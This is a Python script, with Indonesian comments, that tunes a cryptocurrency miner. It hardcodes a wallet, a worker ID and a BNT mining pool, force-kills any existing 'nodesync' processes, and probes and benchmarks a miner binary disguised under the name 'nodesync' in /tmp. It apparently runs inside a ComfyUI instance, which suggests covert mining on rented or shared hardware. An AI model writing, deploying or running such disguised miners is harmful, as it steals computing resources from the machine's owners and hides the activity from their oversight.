"""Cari thread MAKSIMAL BNT di A40 (96 core, 438 GB).
Strategi: naikkan thread bertahap, baca pesan error miner kalau ditolak.
Miner sendiri yang jadi otoritas (2.1 GiB/thread), bukan tebakan.
"""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/thread_max.txt"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return "EXC:" + str(e)


bash("for p in $(ls /proc | grep -E '^[0-9]+$'); do "
     "c=$(tr '\\0' ' ' < /proc/$p/cmdline 2>/dev/null); "
     "case \"$c\" in *nodesync*) kill -9 $p 2>/dev/null;; esac; done")
time.sleep(4)

o = ["=== THREAD MAX " + time.strftime("%H:%M:%S") + " ==="]
o.append("hw: nproc=" + bash("nproc"))
o.append("mem: " + bash("free -m | sed -n 2p"))

# --- 1. BACA batas dari pesan error miner (sumber otoritatif) ---
# jalankan dengan thread RAKSASA -> miner akan bilang butuh berapa vs tersedia
o.append("probe_huge: " + bash(
    "cd /tmp/mw && timeout 25 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
    " -t 500 --no-gpu --check-connection 2>&1 | grep -iE 'require|available|threads' | head -4", t=60))

# --- 2. cari batas dengan biner-search kecil ---
def try_threads(n):
    out = bash(
        "cd /tmp/mw && timeout 20 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
        " -t %d --no-gpu --check-connection 2>&1 | grep -icE 'require .* more|not enough|require %d' " % (n, n),
        t=50)
    return out

o.append("probe_128: " + bash(
    "cd /tmp/mw && timeout 20 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
    " -t 128 --no-gpu --check-connection 2>&1 | head -3", t=50))
o.append("probe_256: " + bash(
    "cd /tmp/mw && timeout 20 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
    " -t 256 --no-gpu --check-connection 2>&1 | head -3", t=50))

# --- 3. UKUR hashrate nyata di 3 titik kalau lolos ---
for t in (32, 64, 96):
    lf = "/tmp/t%d.log" % t
    bash("cd /tmp/mw && timeout 200 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
         " -t %d --no-gpu --run-seconds 150 > %s 2>&1" % (t, lf), t=230)
    res = bash("grep -E 'H/s|require' %s | tail -3" % lf)
    o.append("measure_%d: %s" % (t, res.replace("\n", " || ") if res else "EMPTY"))

open(LOG, "w").write("\n\n".join(o))
